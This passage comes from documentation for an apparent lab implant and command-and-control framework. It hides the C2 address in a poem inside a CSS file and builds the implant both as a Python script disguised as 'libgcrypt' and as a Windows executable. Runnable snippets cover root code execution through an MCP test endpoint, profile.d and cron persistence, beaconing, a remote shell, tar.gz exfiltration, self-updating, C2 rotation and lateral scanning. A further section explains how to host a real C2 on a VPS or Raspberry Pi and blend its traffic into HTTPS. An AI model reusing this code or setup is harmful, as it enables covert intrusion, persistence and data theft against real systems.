  holding only what you want to move.

### 6.5 Second-target Windows build

The same implant can also be frozen into a **standalone Windows executable**, so
the lab can be exercised on a Windows box (the `dashboard.py` rotation test in
§6.2 step 6 uses exactly this binary).

**Artifact:** `poellm-lab/dist/poellm-implant-kali/dist/poem.exe`
(10,138,068 bytes ≈ 9.7 MB, PyInstaller onefile, built on this Windows host;
renamed from `libgcrypt.exe` to `poem.exe`).

Built and smoke-tested on this machine:

```powershell
python -m pip install --user pyinstaller      # PyInstaller 6.22.3, Python 3.15.2
python -m PyInstaller --onefile --clean --name libgcrypt libgcrypt.py
# -> dist\libgcrypt.exe
```

Verified against a local `http.server` serving the poem:

```text
$ libgcrypt.exe --resolve-only --support http://127.0.0.1:8082/dash.css
92.119.165.74 fresh                 # before editing the poem
92.119.165.201 fresh                # after string -> glass (§4.3 rotation)
```

So the Windows binary reproduces the same dead-drop resolution and the same
one-word rotation: the C2 moves, the binary hash does not.

> **Scope note:** this is the lab's safe stand-in. The **exfil** path works on
> Windows too (§6.4) — Windows 11 ships `tar.exe`, so `tar czf - -C <folder> .`
> runs natively and was tested end-to-end.

---

## 7. Persistence, privilege escalation and minimal-code guide

This section documents the implant's two post-exploitation behaviours that the
lab exercises — **privilege escalation** (the initial-access path) and
**persistence** — and then gives a **minimal-code snippet for every technique**
so each one can be reproduced on its own.

### 7.1 Privilege escalation — a normal API key becomes root

The lab has **no local privilege-escalation chain** (no SUID/sudo/kernel bug).
The escalation is **"unprivileged application credential → root code
execution"**: the forged `POST /mcp-rest/test/connection` is an *authenticated*
LiteLLM MCP **preview** feature, but the handler runs `command`+`args` as the
service account — and the service runs as **root** (no `USER` in the victim
[`Dockerfile`](file:///c:/Users/PC/Pictures/Poellm%20lab/poellm-lab/lab/victim/Dockerfile),
so [`entrypoint.sh`](file:///c:/Users/PC/Pictures/Poellm%20lab/poellm-lab/lab/victim/entrypoint.sh)
execs the mock as UID 0).

```
Bearer key (app-level credential) ──▶ POST /mcp-rest/test/connection
        ──▶ subprocess.run(command, args) as root ──▶ UID 0 shell
```

**How to test it** (victim1 is published on `127.0.0.1:4000`):

**(a) Prove the RCE returns root:**

```powershell
curl.exe -s -X POST http://127.0.0.1:4000/mcp-rest/test/connection `
  -H "Authorization: Bearer sk-lab-0001" -H "Content-Type: application/json" `
  -d '{\"server\":{\"command\":\"/bin/sh\",\"args\":[\"-c\",\"id\"]}}'
# -> {"ok": true, "rc": 0, "stdout": "uid=0(root) gid=0(root) groups=0(root)\n", ...}
```

The pytest form is [`test_authenticated_execution`](file:///c:/Users/PC/Pictures/Poellm%20lab/poellm-lab/tests/test_05_exploit.py#L9-L11),
which asserts `"root" in r.json()["stdout"]`.

**(b) Prove root via a root-only write.** Installing persistence (§7.2) writes
into root-owned `/etc`, so a successful install is itself proof of escalation:

```powershell
docker compose exec -T victim1 sh -c '~/.local/lib/libgcrypt --install-persist'
docker compose exec -T victim1 sh -c 'ls -l /etc/profile.d/00-libgcrypt.sh /etc/cron.d/libgcrypt; cat /etc/cron.d/libgcrypt'
# -> -rw-r--r-- root root …   ;   */5 * * * * root /root/.local/lib/libgcrypt --loop
```

**(c) Negative controls** (the escalation is gated, not free):

```powershell
# no Authorization header -> 401
curl.exe -s -o NUL -w "%{http_code}`n" -X POST http://127.0.0.1:4000/mcp-rest/test/connection -H "Content-Type: application/json" -d '{\"server\":{\"command\":\"/bin/sh\",\"args\":[\"-c\",\"id\"]}}'
# patched victim2 (MCP_PREVIEW=0), correct key -> 404
curl.exe -s -o NUL -w "%{http_code}`n" -X POST http://127.0.0.1:4001/mcp-rest/test/connection -H "Authorization: Bearer sk-lab-0002" -H "Content-Type: application/json" -d '{\"server\":{\"command\":\"/bin/sh\",\"args\":[\"-c\",\"id\"]}}'
```

Expect `401` then `404` — mirroring `test_no_key_rejected` /
`test_patched_target_refuses`.

### 7.2 Persistence — profile.d + cron.d

The implant installs **two OS-level hooks**, both in
[`install_persist()`](file:///c:/Users/PC/Pictures/Poellm%20lab/poellm-lab/lab/implant/libgcrypt#L113-L118):

| Hook | File | Trigger | Runs as |
| --- | --- | --- | --- |
| Login-shell | `/etc/profile.d/00-libgcrypt.sh` | any login shell (`sh -l`, SSH, user session) | the logging-in user |
| Cron | `/etc/cron.d/libgcrypt` (`*/5 * * * *`) | every 5 minutes | **root** |

Both write under `/etc`, which is root-owned — so they only land because the
implant already runs as root (§7.1).

**How to test it:** [`test_07_persistence.py`](file:///c:/Users/PC/Pictures/Poellm%20lab/poellm-lab/tests/test_07_persistence.py)
— `test_no_beacon_after_restart` (a plain `docker compose restart victim1` yields
**no** beacons → no implicit persistence) and `test_persist_via_profile_d` (run
`--install-persist`, open a login shell `sh -lc true`, and the beacons resume).
Manually:

```powershell
docker compose exec -T victim1 sh -c '~/.local/lib/libgcrypt --install-persist'
docker compose exec -T victim1 sh -lc 'true'      # a login shell sources profile.d
docker compose exec -T operator make beacons      # count keeps climbing
```

For the **Windows** target (`poem.exe`) these POSIX hooks are **not**
re-implemented; only the beacon/exfil channels are.

### 7.3 Minimal code per technique

Compact, runnable snippets taken from the lab artefacts — one per step of the
kill chain.

**Dead-drop resolution** — the core (`lab/implant/resolver.py`):
```python
import resolver
resolver.resolve(resolver.fetch(
    "http://dropbox/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css"))
# -> "92.119.165.74"
```

**Privilege escalation / initial access** — forged MCP preview (`lab/operator/exploit.py`):
```python
import requests
requests.post("http://victim1:4000/mcp-rest/test/connection",
    json={"server": {"command": "/bin/sh", "args": ["-c", "id"]}},
    headers={"Authorization": "Bearer sk-lab-0001"}, timeout=20).json()
# -> {"ok": true, "rc": 0, "stdout": "uid=0(root) ...", ...}
```

**Persistence** — profile.d + cron.d (`libgcrypt:install_persist`):
```python
from pathlib import Path
HOME = Path.home()
Path("/etc/profile.d/00-libgcrypt.sh").write_text(
    f"nohup {HOME}/.local/lib/libgcrypt --loop >/dev/null 2>&1 &\n")
Path("/etc/cron.d/libgcrypt").write_text(
    f"*/5 * * * * root {HOME}/.local/lib/libgcrypt --loop\n")
```

**Beacon** — fixed-size JSON over TCP 3778:
```python
import json, socket, time
body = {"id": "412284a2c415", "ip": "92.119.165.74", "stale": False,
        "ts": int(time.time()), "pad": ""}
raw = json.dumps(body).encode()
if len(raw) < 64:
    body["pad"] = "A" * (64 - len(raw)); raw = json.dumps(body).encode()
with socket.create_connection(("92.119.165.74", 3778), timeout=4) as s:
    s.sendall(raw + b"\n")          # constant ≥64 B frame
```

**Remote shell** — base64 lines on 5001:
```python
import base64, socket
s = socket.create_connection(("92.119.165.74", 5001), timeout=5); f = s.makefile("rwb")
for cmd in ("id", "hostname"):
    f.write(base64.b64encode(cmd.encode()) + b"\n"); f.flush()
    print(base64.b64decode(f.readline()).decode(), end="")
```

**Exfil** — 8-byte big-endian length + tar.gz on 9999:
```python
import socket, subprocess
data = subprocess.run(["tar", "czf", "-", "-C", "/path/to/folder", "."],
                      capture_output=True, check=True).stdout
with socket.create_connection(("92.119.165.74", 9999), timeout=10) as s:
    s.sendall(len(data).to_bytes(8, "big") + data)
```

**Self-update** — overwrite self from the C2's HTTP(81):
```python
from pathlib import Path
import os, urllib.request
me = Path(__file__).resolve()
me.write_text(urllib.request.urlopen(
    "http://92.119.165.74:81/private/python3.6").read().decode())
os.chmod(me, 0o755)                 # on-disk binary mutates; hash changes
```

**Rotation** — one-word poem edit (moves the C2, binary unchanged):
```python
import re
text = open("dash.css").read()
text = re.sub(r"(each pulse of\s.*?)([A-Za-z][A-Za-z'-]*)(\s+threading)",
              lambda m: m.group(1) + "glass" + m.group(3), text, count=1, flags=re.I)
open("dash.css", "w").write(text)   # 92.119.165.74 -> 92.119.165.201
```

**Lateral scan** — a victim becomes a scanner (`libgcrypt:scan`):
```python
import socket
base = "92.119.165"
for h in range(1, 255):
    for p in (3000, 4000):
        try:
            socket.create_connection((f"{base}.{h}", p), timeout=0.3).close()
            print(f"{base}.{h}:{p} open")
        except OSError:
            pass
```

---

## 8. Standing up your own C2: VPS or Raspberry Pi

Everything the implant needs from a C2 is a **reachable address** plus a few open
TCP ports. Any always-on box you control — a **VPS** or a **Raspberry Pi** — can
play that role, and `c2-host/dashboard.py` is stdlib-only (just Python 3), so it
runs unmodified on either. The one real constraint is the **address**: because
the poem encodes only the 19 dictionary values per octet (§5.2), the box's
public IP must be **decodable**.

### 8.1 Pick a decodable address

The C2 IP must have all four octets in
`{7, 8, 13, 17, 31, 41, 44, 55, 64, 66, 74, 88, 92, 99, 119, 120, 165, 201, 230}`.

* **If your box's main IP already decodes** — use it as-is.
* **If it doesn't** — attach a matching **secondary / alias address** (most
  VPS providers sell extra IPv4s; a Pi can use a LAN address, or a port-forwarded
  public one). Assign it to the interface directly:

  ```bash
  # give the box one of the 130,321 reachable addresses
  sudo ip addr add 92.119.165.74/32 dev eth0     # or dev wlan0 on a Pi
  ```

* **If you can't get a decodable address at all**, the alternative is to **grow
  the dictionary to 256 words** (one per byte) so *any* IP encodes — at the cost
  of a much larger, less "innocent-looking" poem.

### 8.2 Open the ports and run the C2

```bash
# Debian/Ubuntu on a VPS, or Raspberry Pi OS — open the C2 ports
sudo ufw allow 8890/tcp 3778/tcp 9999/tcp      # + 5001/5002/81/8080 if you use c2_host.py
# (also open these in the provider's firewall / security group, or your router)

# copy the lab's c2-host/ over, then run the dashboard (stdlib only)
python3 /opt/poellm/c2-host/dashboard.py
```

Keep it running across reboots with a tiny systemd unit:

```ini
# /etc/systemd/system/poellm-c2.service
[Unit]
Description=PoeLLM C2
After=network-online.target

[Service]
ExecStart=/usr/bin/python3 /opt/poellm/c2-host/dashboard.py
WorkingDirectory=/opt/poellm/c2-host
Restart=always

[Install]
WantedBy=multi-user.target
```

```bash
sudo systemctl enable --now poellm-c2
```

### 8.3 Point the poem at the box

Once the VPS/Pi owns the address, aim the dead drop at it from the dashboard:

```
POST /api/setip   {"ip": "92.119.165.74"}
```

or edit the published `dash.css` in the `poem` repo directly. The implant does not
care whether the C2 is a VPS, a Pi, or the Windows host — it just connects to the
**resolved** address, so nothing on the target changes when you move servers.

### 8.4 VPS vs Raspberry Pi vs Windows host

| | VPS | Raspberry Pi (home) | Windows host (this lab) |
| --- | --- | --- | --- |
| Address | stable public IPv4; add an alias if needed | LAN IP easy, **public** IP needs port-forward; often CGNAT | LAN IP; needs the planted `/32` for the poem's address |
| Reachability | any time, from anywhere | only when your uplink is up | only on the LAN |
| Run the C2 | `python3 dashboard.py`, all ports open | same, forward ports on the router | `python c2-host\dashboard.py` |
| Auto-start | systemd (`Restart=always`) | systemd on Pi OS | scheduled task / manual |
| Best for | a stable, decodable C2 address | a cheap always-on lab node | the bundled VM exfil demo |

### 8.5 Operating notes

* **Match the address to the poem.** The C2 only answers where the poem points;
  if you move boxes, run `/api/setip` (or edit `dash.css`) to retarget.
* **TLS / port hygiene.** Front the dashboard and the poem fetch with a reverse
  proxy on **443** (`nginx`) so the asset `GET` and the beacon blend into normal
  HTTPS traffic; change the default ports and rate-limit.
* **Don't expose the UI.** Bind the dashboard to `127.0.0.1` and reach it over an
  SSH tunnel or a VPN; only the beacon/exfil ports need to be public.
* **Dynamic IPs.** A residential Pi's public IP changes (DDNS) and may sit behind
  CGNAT with **no** inbound path — a small VPS is the reliable choice for a
  stable, decodable address.
* **Firewall both layers.** Open the ports in the OS firewall **and** the
  provider's security group / the router's port-forward, or the SYNs never land.

---

## 9. How to reproduce

```bash
cd poellm-lab
docker compose up -d --build
docker compose exec victim1 sh -c 'mkdir -p ~/.local/lib ~/.local/share'
docker compose exec -T operator python exploit.py --target victim1     # infect
docker compose exec -T operator python -m pytest -q -p no:cacheprovider /lab/tests
docker compose exec -T operator python rotate.py --word glass          # rotate
```

---

## 10. Caveats

* **`make` is not installed on this host**; the underlying
  `docker compose exec -T operator …` commands were run directly (the `Makefile`
  targets do the same).
* The **full lab is uncommitted**; only the poem is published on GitHub
  (`main@83dc966`).
* The **pcap** required the two fixes in §5.5; it is now populated, but the
  authoritative evidence remains `out/c2.log` plus the drop box's access log.

---

## 11. File map (key paths)

| Path | Role |
| --- | --- |
| `poellm-lab/docker-compose.yml` | 6 services; `92.119.165.0/24`; capture fixes |
| `poellm-lab/lab/implant/resolver.py` | resolver (verbatim rules; anchors; ORDER 3,4,1,2) |
| `poellm-lab/lab/implant/resolver.c` | C resolver (rule 4 aligned to Python) |
| `poellm-lab/lab/implant/libgcrypt` | safe implant (beacon/shell/scan/mine/exfil/update/persist) |
| `poellm-lab/lab/operator/exploit.py` | forged `POST /mcp-rest/test/connection` |
| `poellm-lab/lab/operator/rotate.py` | one-word rotation (`--anchor 2`) |
| `poellm-lab/lab/dropbox/www/…/dash.css` | the poem (= `main@83dc966`) |
| `poellm-lab/detections/` | `poellm.bpf`, `suricata.rules`, `sigma.yml` |
| `poellm-lab/out/c2.log` | run evidence (173 beacons, 3 downloads, 3 exfil) |
| `poellm-lab/dist/poellm-implant-kali/resolver.py` | resolver loaded by the dashboard (source of the dictionary) |
| `poellm-lab/dist/poellm-implant-kali/dash.css` | poem mirror kept in sync by the dashboard |
| `poellm-lab/dist/poellm-implant-kali/dist/poem.exe` | Windows single-file executable (PyInstaller onefile; renamed from `libgcrypt.exe`) |
| `poellm-lab/c2-host/c2_host.py` | host-side C2 (beacon/shell/update/exfil + HTTP 81 + browse 8080) |
| `poellm-lab/c2-host/dashboard.py` | one-file operator dashboard: poem edit/upload, host-side C2 ban, in-VM rotation test, docx/ppt/pdf/image zip collector (§6.3) |
| `poellm-lab/c2-host/received/` | runtime dir (git-ignored): `exfil-*.tgz` and collector `loot-*.zip` shipped from `win115` |
| `poellm-lab/c2-host/setup-address.ps1` / `.cmd` | plant `92.119.165.74/32` on the host + open the firewall (elevated) |
